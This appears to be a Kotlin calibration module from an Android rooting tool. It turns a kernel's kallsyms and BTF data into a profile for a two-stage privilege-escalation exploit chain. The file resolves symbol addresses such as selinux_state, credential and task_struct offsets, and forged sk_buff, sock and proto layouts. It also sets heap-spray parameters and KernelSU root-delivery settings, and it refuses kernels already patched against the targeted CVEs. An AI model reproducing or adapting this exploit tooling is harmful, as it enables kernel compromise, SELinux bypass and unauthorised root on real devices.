package com.uhidroot.app.calib

import com.uhidroot.app.backend.KernelFamily

/**
 * 把一台内核的 BTF + kallsyms 折成 UAR + DirtyWrap（CVE-2026-143204 + CVE-2026-145930）
 * payload 直接能吃的 profile JSON。
 *
 * 两条链路的参数都放在同一份扁平配置档里：
 *  - CVE-2026-143204（RebirthRoot / UAR）：socket/task_struct/io_ring_ctx/sk_buff 偏移与
 *    selinux_state / anon_pipe_buf_ops / 析构函数符号地址；
 *  - CVE-2026-145930（Dirty Wrap）：只依赖用户态 ELF 布局，libbase hook/cave 允许为 0
 *    （运行时按 ELF 动态定位），配置档只保留路径、触发属性与 root 交付方式。
 *
 * 纪律与旧标定器一致：只改模板里已有的键；推不出来的内核相关键硬失败，绝不从模板猜。
 */
internal object UarCalib {

    /** 与内核无关的键：路径、用户态约定、调参几何与固定架构常量。 */
    val KERNEL_INDEPENDENT: Set<String> = setOf(
        "format", "cve", "arch", "page_size", "label", "verified",
        "kaslr_align", "kaslr_max", "slide_align", "slide_max",
        "kernel_va_min", "kernel_va_max",
        "uar_passes",
        "spray_pairs", "spray_len", "spray_count", "spray_spread_ms",
        "spray_burst_min", "spray_burst_step", "spray_wait_ms",
        "spray_hold_wait_ms", "spray_fill", "spray_trigger_rounds",
        "spray_respray_rounds", "spray_cpu", "spray_skb_req",
        "pm_binder_lib", "pm_service", "pm_interface",
        "pm_txn_get_application_info", "pm_txn_get_package_info", "pm_user_id",
        "ksu_manager", "ksu_manager_apk_root", "selinux_shell_domain",
        "ksu_workdir", "ksu_module_name", "ksu_ksud_name", "ksu_ksud_path",
        "ksu_ksu_bin_dir", "ksu_modules_dir", "ksu_lib_subpath", "ksu_lib_subpath_v8a",
        "dw_libbase_path", "dw_getproperty_symbol", "dw_trigger_prop",
        "dw_toybox_path", "dw_libbase_hook_off", "dw_libbase_cave_off",
        "dw_toybox_hook_off", "dw_toybox_cave_off",
        "root_method", "root_port",
    )

    /** 符号地址：kallsyms 名字 → profile 键。 */
    val SYM_KEYS: Map<String, List<String>> = linkedMapOf(
        "sym_selinux_state" to listOf("selinux_state"),
        "sym_anon_pipe_buf_ops" to listOf("anon_pipe_buf_ops"),
        "sym_sock_rfree" to listOf("sock_rfree", "__cfi_sock_rfree"),
        "sym_sock_wfree" to listOf("__sock_wfree", "sock_wfree"),
        "sym_io_rsrc_put_work" to listOf("io_rsrc_put_work", "io_fallback_req_func"),
        "sym_fair_sched_class" to listOf("fair_sched_class"),
    )

    data class Built(
        val json: String,
        val derived: Int,
        val problems: List<String>,
        val notes: List<String>,
    ) {
        val ok: Boolean get() = problems.isEmpty()
    }

    private val Q: String = 34.toChar().toString()

    private fun printable(v: String): String = v.filter {
        it.isLetterOrDigit() || it == '.' || it == '-' || it == '_' || it == '+' ||
            it == ' ' || it == ':' || it == '/' || it == '(' || it == ')' || it == '@' || it == '^'
    }

    fun build(
        template: String,
        release: String,
        pageSize: Int,
        image: ByteArray,
        relativeBase: Long,
        symbols: Map<String, Long>,
        btf: Btf?,
    ): Built {
        val parsed = entries(template)
        if (parsed.isEmpty()) {
            return Built(template, 0, listOf("template is not a flat JSON object"), emptyList())
        }
        val duplicate = duplicateKeys(parsed)
        if (duplicate.isNotEmpty()) {
            return Built(template, 0, listOf("template has duplicate key: " + duplicate.joinToString(",")), emptyList())
        }
        val problems = ArrayList<String>()
        val notes = ArrayList<String>()
        val old = LinkedHashMap<String, String>()
        for (e in parsed) if (!old.containsKey(e.key)) old[e.key] = e.token
        val next = LinkedHashMap<String, String>()

        fun put(key: String, token: String) {
            if (!old.containsKey(key)) {
                problems.add("template is missing key " + key)
                return
            }
            next[key] = token
        }

        fun putNum(key: String, v: Long) = put(key, v.toString())
        fun putStr(key: String, v: String) = put(key, Q + printable(v) + Q)
        fun putHex(key: String, v: Long) = put(key, Q + "0x" + java.lang.Long.toHexString(v) + Q)

        fun missing(key: String, message: String) {
            if (key in KERNEL_INDEPENDENT) {
                notes.add(message + "; template value kept for " + key)
            } else {
                problems.add(message + "; " + key + " cannot be inherited from the template")
            }
        }

        putNum("format", 1)
        putStr("cve", "CVE-2026-143204+CVE-2026-145930")
        putStr("arch", "arm64")
        putNum("page_size", pageSize.toLong())
        if (release.isBlank() || release == "?") {
            problems.add("kernel release string is empty; the payload compares uname() exactly")
        } else {
            putStr("release", release)
            putStr("label", "in-app " + release.take(64))
            if (KernelFamily.of(release) !in KernelFamily.TEMPLATE_FAMILIES) {
                problems.add("unsupported kernel family for " + release)
            }
            if (!KernelFamily.isVulnerable(release)) {
                problems.add("kernel " + release + " is already patched against CVE-2026-143204/145930")
            }
        }

        // ---- 符号地址：kallsyms ------------------------------------------------
        for ((key, names) in SYM_KEYS) {
            var addr = 0L
            var found = ""
            for (n in names) {
                val v = symbols[n] ?: 0L
                if (v != 0L) {
                    addr = v
                    found = n
                    break
                }
            }
            if (addr == 0L) {
                problems.add("symbol " + names[0] + " not in kallsyms (needed for " + key + ")")
            } else {
                putHex(key, addr)
                if (found != names[0]) notes.add("symbol " + names[0] + " resolved via alias " + found)
            }
        }

        // ---- 结构体偏移：BTF ---------------------------------------------------
        if (btf == null) {
            problems.add("this image carries no BTF: struct offsets cannot be derived")
        } else {
            fun size(struct: String, key: String) {
                val v = btf.sizeOf(struct)
                if (v == null) problems.add("BTF has no struct " + struct + " (needed for " + key + ")")
                else putNum(key, v.toLong())
            }

            fun off(struct: String, member: String, key: String) {
                val v = btf.memberOffset(struct, member)
                if (v == null) problems.add("BTF " + struct + "." + member + " missing (needed for " + key + ")")
                else putNum(key, v.toLong())
            }

            fun aliasOff(struct: String, members: List<String>, key: String) {
                for (m in members) {
                    val v = btf.memberOffset(struct, m)
                    if (v != null) {
                        putNum(key, v.toLong())
                        return
                    }
                }
                problems.add("BTF " + struct + " has none of " + members.joinToString("/") + " (needed for " + key + ")")
            }

            // task_struct
            off("task_struct", "stack", "ts_off_stack")
            off("task_struct", "sched_class", "ts_off_sched_class")
            off("task_struct", "group_leader", "ts_off_group_leader")
            val tg = btf.memberOffset("task_struct", "thread_group")
            if (tg == null) {
                problems.add("BTF task_struct.thread_group missing (needed for ts_off_thread_group_*)")
            } else {
                putNum("ts_off_thread_group_next", tg.toLong())
                putNum("ts_off_thread_group_prev", (tg + 8).toLong())
            }
            val tn = btf.memberOffset("task_struct", "thread_node")
            if (tn == null) {
                problems.add("BTF task_struct.thread_node missing (needed for ts_off_thread_node_*)")
            } else {
                putNum("ts_off_thread_node_next", tn.toLong())
                putNum("ts_off_thread_node_prev", (tn + 8).toLong())
            }
            off("task_struct", "real_cred", "ts_off_real_cred")
            off("task_struct", "cred", "ts_off_cred")

            // io_ring_ctx
            aliasOff("io_ring_ctx", listOf("rings"), "io_ring_ctx_rings_off")
            aliasOff("io_ring_ctx", listOf("sq_sqes", "sqes"), "io_ring_ctx_sqes_off")
            aliasOff("io_ring_ctx", listOf("sq_creds"), "io_ring_ctx_sq_creds_off")
            aliasOff("io_ring_ctx", listOf("sq_data", "sqdata"), "io_ring_ctx_sqdata_off")
            aliasOff("io_ring_ctx", listOf("io_rsrc_put_work", "rsrc_put_work", "work"), "io_ring_ctx_work1_off")
            aliasOff("io_ring_ctx", listOf("work2", "io_fallback_req_work", "fallback_work"), "io_ring_ctx_work2_off")

            // sk_buff / skb_shared_info
            val rbn = btf.memberOffset("sk_buff", "rbnode") ?: btf.memberOffset("sk_buff", "rb")
            val rpc = btf.memberOffset("rb_node", "__rb_parent_color")
            val rrt = btf.memberOffset("rb_node", "rb_right")
            val rlt = btf.memberOffset("rb_node", "rb_left")
            if (rbn != null && rpc != null && rrt != null && rlt != null) {
                putNum("skb_rb_parent_color_off", (rbn + rpc).toLong())
                putNum("skb_rb_right_off", (rbn + rrt).toLong())
                putNum("skb_rb_left_off", (rbn + rlt).toLong())
            } else {
                aliasOff("sk_buff", listOf("__rb_parent_color", "rb_parent_color"), "skb_rb_parent_color_off")
                aliasOff("sk_buff", listOf("rb_right"), "skb_rb_right_off")
                aliasOff("sk_buff", listOf("rb_left"), "skb_rb_left_off")
            }
            aliasOff("sk_buff", listOf("sk"), "skb_sk_off")
            aliasOff("sk_buff", listOf("destructor"), "skb_destructor_off")
            aliasOff("sk_buff", listOf("cloned"), "skb_cloned_off")
            aliasOff("sk_buff", listOf("active_extensions"), "skb_active_extensions_off")
            aliasOff("sk_buff", listOf("end"), "skb_end_off")
            aliasOff("sk_buff", listOf("head"), "skb_head_off")
            aliasOff("sk_buff", listOf("truesize"), "skb_truesize_off")
            aliasOff("sk_buff", listOf("users"), "skb_users_off")
            val fclone = btf.memberOffset("sk_buff_fclones", "fclone_ref")
                ?: btf.memberOffset("sk_buff", "fclone_ref")
            if (fclone == null) problems.add("BTF sk_buff_fclones.fclone_ref missing (needed for skb_fclone_ref_off)")
            else putNum("skb_fclone_ref_off", fclone.toLong())
            aliasOff("skb_shared_info", listOf("dataref"), "skb_shinfo_dataref_off")

            // socket / proto / cred / selinux
            aliasOff("sock", listOf("sk_prot", "sk_prot_creator"), "sock_sk_prot_off")
            aliasOff("sock", listOf("sk_rmem_alloc"), "sock_fake_field_e8_off")
            aliasOff("sock", listOf("sk_forward_alloc"), "sock_fake_field_100_off")
            aliasOff("proto", listOf("memory_allocated", "sysctl_mem"), "proto_fake_field_e8_off")
            aliasOff("sock", listOf("sk_wmem_alloc"), "sock_sk_wmem_alloc_off")
            off("cred", "cap_permitted", "cred_cap_permitted_off")
            size("cred", "cred_bytes")
            aliasOff("selinux_state", listOf("enforcing"), "selinux_state_enforcing_off")
        }

        // 与内核相关但非 BTF 的几何常量保留模板值（已在 KERNEL_INDEPENDENT 中）。
        val json = render(template, next + mapOf("verified" to "0"))
        val fromTemplate = (entries(template).map { it.key }.toSet() - next.keys - KERNEL_INDEPENDENT - setOf("release", "verified"))
        if (fromTemplate.isNotEmpty()) {
            problems.add("kernel-dependent keys not derived from this kernel: " + fromTemplate.sorted().joinToString(","))
        } else {
            notes.add("all kernel-dependent keys derived (" + KERNEL_INDEPENDENT.size + " keys are kernel-independent by design)")
        }
        val merged = ArrayList<String>(problems)
        merged.addAll(validate(json))
        return Built(json, next.size + 1, merged.distinct(), notes.distinct())
    }

    private val REQUIRED_NUMBERS = listOf(
        "format", "verified", "page_size",
        "kaslr_align", "kaslr_max", "slide_align", "slide_max",
        "kernel_va_min", "kernel_va_max",
        "ts_off_stack", "ts_off_sched_class", "ts_off_group_leader",
        "ts_off_thread_group_next", "ts_off_thread_group_prev",
        "ts_off_thread_node_next", "ts_off_thread_node_prev",
        "ts_off_real_cred", "ts_off_cred",
        "io_ring_ctx_rings_off", "io_ring_ctx_sqes_off", "io_ring_ctx_sq_creds_off",
        "io_ring_ctx_sqdata_off", "io_ring_ctx_work1_off", "io_ring_ctx_work2_off",
        "skb_rb_parent_color_off", "skb_rb_right_off", "skb_rb_left_off",
        "skb_sk_off", "skb_destructor_off", "skb_cloned_off", "skb_active_extensions_off",
        "skb_end_off", "skb_head_off", "skb_truesize_off", "skb_users_off",
        "skb_fclone_ref_off", "skb_shinfo_dataref_off",
        "sock_sk_prot_off", "sock_fake_field_e8_off", "sock_fake_field_100_off",
        "proto_fake_field_e8_off", "cred_cap_permitted_off", "cred_bytes",
        "sock_sk_wmem_alloc_off", "selinux_state_enforcing_off",
        "uar_passes",
        "spray_pairs", "spray_len", "spray_count", "spray_spread_ms",
        "spray_burst_min", "spray_burst_step", "spray_wait_ms",
        "spray_hold_wait_ms", "spray_fill", "spray_trigger_rounds",
        "spray_respray_rounds", "spray_cpu", "spray_skb_req",
        "pm_txn_get_application_info", "pm_txn_get_package_info", "pm_user_id",
        "root_port", "dw_libbase_hook_off", "dw_libbase_cave_off",
        "dw_toybox_hook_off", "dw_toybox_cave_off",
    )

    private val REQUIRED_STRINGS = listOf(
        "cve", "release", "arch", "label", "selinux_shell_domain",
        "ksu_manager", "ksu_manager_apk_root", "ksu_workdir", "ksu_module_name",
        "ksu_ksud_name", "ksu_ksud_path", "ksu_ksu_bin_dir", "ksu_modules_dir",
        "ksu_lib_subpath", "ksu_lib_subpath_v8a",
        "dw_libbase_path", "dw_getproperty_symbol", "dw_trigger_prop",
        "dw_toybox_path", "root_method",
    )

    /** 与 payload 的 profile_validate 等价的硬条件。 */
    fun validate(json: String): List<String> {
        val parsed = entries(json)
        if (parsed.isEmpty()) return listOf("profile is not a flat JSON object")
        val duplicate = duplicateKeys(parsed)
        if (duplicate.isNotEmpty()) return listOf("duplicate profile key: " + duplicate.joinToString(","))
        val m = LinkedHashMap<String, String>()
        for (e in parsed) if (!m.containsKey(e.key)) m[e.key] = e.token
        val p = ArrayList<String>()

        fun num(key: String): Long? = m[key]?.let { numOf(it) }
        fun need(key: String): Long {
            val v = num(key)
            if (v == null || v == 0xFFFF_FFFFL || v == -1L) {
                p.add("missing or non-numeric: " + key)
                return 0L
            }
            return v
        }
        fun text(key: String): String {
            val raw = m[key]?.trim() ?: ""
            val quoted = raw.length >= 2 && raw[0] == 34.toChar() && raw[raw.length - 1] == 34.toChar()
            val v = if (quoted) raw.substring(1, raw.length - 1).trim() else ""
            if (v.isEmpty()) p.add("missing string: " + key)
            return v
        }
        fun inRange(key: String, v: Long, lo: Long, hi: Long) {
            if (v < lo || v > hi) p.add(key + " must be " + lo + ".." + hi + " (got " + v + ")")
        }
        fun fits(key: String, width: Long, limit: Long) {
            val v = need(key)
            val ok = v >= 0 && v <= limit && width >= 0 && width <= limit - v
            if (!ok) p.add(key + " does not fit: offset " + v + " + width " + width + " > " + limit)
        }

        if (need("format") != 1L) p.add("format must be 1")
        val arch = text("arch")
        if (arch.isNotEmpty() && arch != "arm64" && arch != "aarch64") p.add("arch must be arm64 or aarch64")
        inRange("page_size", need("page_size"), 4096, 65536)
        val release = text("release")
        if (release.isNotEmpty()) {
            if (KernelFamily.of(release) !in KernelFamily.TEMPLATE_FAMILIES) {
                p.add("unsupported kernel family in release: " + release)
            }
            if (!KernelFamily.isVulnerable(release)) {
                p.add("release is patched against CVE-2026-143204/145930: " + release)
            }
        }
        inRange("verified", need("verified"), 0, 1)
        val label = text("label")
        if (label.length > 95) p.add("label is too long (max 95 chars): " + label.length)
        val cve = text("cve")
        if (cve.isNotEmpty() && cve != "CVE-2026-143204+CVE-2026-145930") {
            p.add("cve must be CVE-2026-143204+CVE-2026-145930")
        }

        for (k in REQUIRED_NUMBERS) {
            if (m[k] == null) p.add("missing profile key: " + k)
        }
        for (k in REQUIRED_STRINGS) {
            if (m[k] == null) p.add("missing profile key: " + k) else text(k)
        }
        for (k in SYM_KEYS.keys) {
            val v = num(k)
            if (v == null || v == 0L) p.add("symbol address missing: " + k)
            else if (v >= 0) p.add("symbol address is not a kernel pointer: " + k)
        }

        // KASLR / VA 几何
        val ka = need("kaslr_align")
        val km = need("kaslr_max")
        val sa = need("slide_align")
        val sm = need("slide_max")
        if (ka <= 0 || (ka and (ka - 1)) != 0L) p.add("kaslr_align must be a power of two")
        if (sa <= 0 || (sa and (sa - 1)) != 0L) p.add("slide_align must be a power of two")
        if (km <= 0 || ka <= 0 || km % ka != 0L) p.add("kaslr_max must be a positive multiple of kaslr_align")
        if (sm <= 0 || sa <= 0 || sm % sa != 0L) p.add("slide_max must be a positive multiple of slide_align")
        val vaMin = need("kernel_va_min")
        val vaMax = need("kernel_va_max")
        if (vaMin >= vaMax) p.add("kernel_va_min must be below kernel_va_max")
        if (vaMax >= 0) p.add("kernel_va_max must be a kernel pointer")

        // task_struct
        val tsMax = 65_535L
        for (k in listOf(
            "ts_off_stack", "ts_off_sched_class", "ts_off_group_leader",
            "ts_off_thread_group_next", "ts_off_thread_group_prev",
            "ts_off_thread_node_next", "ts_off_thread_node_prev",
            "ts_off_real_cred", "ts_off_cred",
        )) inRange(k, need(k), 0, tsMax)
        if (need("ts_off_thread_group_prev") != need("ts_off_thread_group_next") + 8L) {
            p.add("ts_off_thread_group_prev must be ts_off_thread_group_next + 8")
        }
        if (need("ts_off_thread_node_prev") != need("ts_off_thread_node_next") + 8L) {
            p.add("ts_off_thread_node_prev must be ts_off_thread_node_next + 8")
        }
        if (need("ts_off_cred") < 8L || need("ts_off_cred") <= need("ts_off_real_cred")) {
            p.add("ts_off_cred must sit after ts_off_real_cred")
        }

        // io_ring_ctx：stage A 扫描页最高只读 0x5e0 字节
        for (k in listOf(
            "io_ring_ctx_rings_off", "io_ring_ctx_sqes_off", "io_ring_ctx_sq_creds_off",
            "io_ring_ctx_sqdata_off", "io_ring_ctx_work1_off", "io_ring_ctx_work2_off",
        )) fits(k, 8, 0x5e0)
        if (need("io_ring_ctx_work2_off") != need("io_ring_ctx_work1_off") + 0xC8L) {
            p.add("io_ring_ctx_work2_off must be io_ring_ctx_work1_off + 0xC8")
        }

        // 伪造 sk_buff：C/D 各占 0x400，shinfo 在 +0x200
        inRange("skb_rb_parent_color_off", need("skb_rb_parent_color_off"), 0, 0x1FF)
        inRange("skb_rb_right_off", need("skb_rb_right_off"), 0, 0x1FF)
        inRange("skb_rb_left_off", need("skb_rb_left_off"), 0, 0x1FF)
        inRange("skb_sk_off", need("skb_sk_off"), 0, 0x1FF)
        inRange("skb_destructor_off", need("skb_destructor_off"), 0, 0x1FF)
        inRange("skb_cloned_off", need("skb_cloned_off"), 0, 0x1FF)
        inRange("skb_active_extensions_off", need("skb_active_extensions_off"), 0, 0x1FF)
        inRange("skb_end_off", need("skb_end_off"), 0, 0x1FF)
        inRange("skb_head_off", need("skb_head_off"), 0, 0x1FF)
        inRange("skb_truesize_off", need("skb_truesize_off"), 0, 0x1FF)
        inRange("skb_users_off", need("skb_users_off"), 0, 0x1FF)
        inRange("skb_fclone_ref_off", need("skb_fclone_ref_off"), 0, 0x3FF)
        inRange("skb_shinfo_dataref_off", need("skb_shinfo_dataref_off"), 0, 0x1FF)

        // fake sock 0x800 / fake proto 0xc00 各占 0x400
        for (k in listOf("sock_sk_prot_off", "sock_fake_field_e8_off", "sock_fake_field_100_off", "sock_sk_wmem_alloc_off")) {
            fits(k, 8, 0x400)
        }
        fits("proto_fake_field_e8_off", 8, 0x400)
        val credBytes = need("cred_bytes")
        inRange("cred_bytes", credBytes, 1, 256)
        fits("cred_cap_permitted_off", 8, credBytes)
        inRange("selinux_state_enforcing_off", need("selinux_state_enforcing_off"), 0, 64)

        // UAR 调参
        inRange("uar_passes", need("uar_passes"), 1, 8)
        inRange("spray_pairs", need("spray_pairs"), 1, 64)
        inRange("spray_count", need("spray_count"), 1, 65_536)
        inRange("spray_spread_ms", need("spray_spread_ms"), 0, 10_000)
        inRange("spray_len", need("spray_len"), 256, 65_536)
        inRange("spray_burst_min", need("spray_burst_min"), 32, 65_536)
        inRange("spray_burst_step", need("spray_burst_step"), 8, 4096)
        inRange("spray_wait_ms", need("spray_wait_ms"), 0, 5000)
        inRange("spray_hold_wait_ms", need("spray_hold_wait_ms"), 0, 10_000)
        inRange("spray_fill", need("spray_fill"), 1, 4096)
        inRange("spray_trigger_rounds", need("spray_trigger_rounds"), 1, 16)
        inRange("spray_respray_rounds", need("spray_respray_rounds"), 1, 64)
        inRange("spray_cpu", need("spray_cpu"), 0, 63)
        val skb = need("spray_skb_req")
        if (skb != 0L && skb > 8192) p.add("spray_skb_req must be 0 or <= 8192")

        // DirtyWrap / root delivery
        val method = text("root_method")
        if (method.isNotEmpty() && method !in setOf("combined", "dirtywrap", "ptrace")) {
            p.add("root_method must be combined / dirtywrap / ptrace")
        }
        inRange("root_port", need("root_port"), 1024, 65_535)
        val libbase = text("dw_libbase_path")
        if (libbase.isNotEmpty() && !libbase.startsWith("/")) p.add("dw_libbase_path must be absolute")
        val toybox = text("dw_toybox_path")
        if (toybox.isNotEmpty() && !toybox.startsWith("/")) p.add("dw_toybox_path must be absolute")
        text("dw_getproperty_symbol")
        text("dw_trigger_prop")
        for (k in listOf("dw_libbase_hook_off", "dw_libbase_cave_off", "dw_toybox_hook_off", "dw_toybox_cave_off")) {
            inRange(k, need(k), 0, 0x100_0000)
        }

        // SELinux 域名
        val dom = text("selinux_shell_domain")
        if (dom.isNotEmpty()) {
            val body = if (dom.length > 7) dom.substring(4, dom.length - 3) else ""
            val okDomain = dom.length >= 8 && dom.startsWith("u:r:") && dom.endsWith(":s0") &&
                body.all { it.isLetterOrDigit() || it == '.' || it == '_' }
            if (!okDomain) p.add("selinux_shell_domain must look like u:r:<name>:s0")
        }

        // PM 三元组一致性
        val lib = unquote(m["pm_binder_lib"] ?: "").trim()
        val svc = unquote(m["pm_service"] ?: "").trim()
        val iface = unquote(m["pm_interface"] ?: "").trim()
        val txnApp = num("pm_txn_get_application_info") ?: 0L
        val txnPkg = num("pm_txn_get_package_info") ?: 0L
        val pmUser = num("pm_user_id") ?: 0L
        if (lib.isNotEmpty() || svc.isNotEmpty() || iface.isNotEmpty() || txnApp != 0L || txnPkg != 0L) {
            if (lib.isEmpty() || svc.isEmpty() || iface.isEmpty()) {
                p.add("pm_binder_lib / pm_service / pm_interface must all be set")
            }
            if (txnApp < 1 || txnApp > 0xffff) p.add("pm_txn_get_application_info must be 1..65535")
            if (txnPkg < 1 || txnPkg > 0xffff) p.add("pm_txn_get_package_info must be 1..65535")
            if (pmUser < 0 || pmUser > 999) p.add("pm_user_id must be 0..999")
        }

        return p.distinct()
    }

    // ---- 模板文本 <-> (key, token) 表 -----------------------------------------------

    private class Entry(val key: String, val token: String, val start: Int, val end: Int)

    private fun duplicateKeys(entries: List<Entry>): List<String> =
        entries.groupingBy { it.key }.eachCount().filterValues { it > 1 }.keys.sorted()

    private fun unquote(raw: String): String {
        val t = raw.trim()
        if (t.length >= 2 && t[0] == 34.toChar() && t[t.length - 1] == 34.toChar()) {
            return t.substring(1, t.length - 1)
        }
        return t
    }

    private fun entries(text: String): List<Entry> {
        val list = ArrayList<Entry>()
        var i = 0
        while (i < text.length) {
            val open = text.indexOf(34.toChar(), i)
            if (open < 0) break
            val close = text.indexOf(34.toChar(), open + 1)
            if (close < 0) break
            val key = text.substring(open + 1, close)
            var j = close + 1
            while (j < text.length && text[j].isWhitespace()) j++
            if (j >= text.length || text[j] != 58.toChar()) {
                i = close + 1
                continue
            }
            j++
            while (j < text.length && text[j].isWhitespace()) j++
            val start = j
            var end = -1
            if (j < text.length && text[j] == 34.toChar()) {
                var k = j + 1
                while (k < text.length) {
                    val c = text[k]
                    if (c == 92.toChar()) k += 2
                    else if (c == 34.toChar()) {
                        k++
                        break
                    } else {
                        k++
                    }
                }
                end = k
            } else {
                var k = j
                while (k < text.length && isNumChar(text[k])) k++
                end = k
            }
            if (end > start) {
                list.add(Entry(key, text.substring(start, end), start, end))
                i = end
            } else {
                i = close + 1
            }
        }
        return list
    }

    private fun isNumChar(c: Char): Boolean =
        c.isDigit() || c.code == 45 || c.code == 120 || c.code == 88 ||
            (c.code in 97..102) || (c.code in 65..70)

    private fun render(template: String, next: Map<String, String>): String {
        if (next.isEmpty()) return template
        val sb = StringBuilder(template.length + 64)
        var cursor = 0
        for (e in entries(template)) {
            val token = next[e.key] ?: continue
            sb.append(template, cursor, e.start)
            sb.append(token)
            cursor = e.end
        }
        sb.append(template, cursor, template.length)
        return sb.toString()
    }

    private fun numOf(token: String): Long? {
        val t = unquote(token)
        if (t.isEmpty()) return null
        val neg = t[0] == 45.toChar()
        val body = if (neg) t.substring(1) else t
        if (body.isEmpty()) return null
        val hex = body.length > 2 && body[0] == 48.toChar() && (body[1] == 120.toChar() || body[1] == 88.toChar())
        val v = try {
            if (hex) {
                val b = body.substring(2)
                try {
                    java.lang.Long.parseLong(b, 16)
                } catch (e2: NumberFormatException) {
                    java.lang.Long.parseUnsignedLong(b, 16)
                }
            } else {
                java.lang.Long.parseLong(body, 10)
            }
        } catch (e: NumberFormatException) {
            return null
        }
        return if (neg) -v else v
    }
}
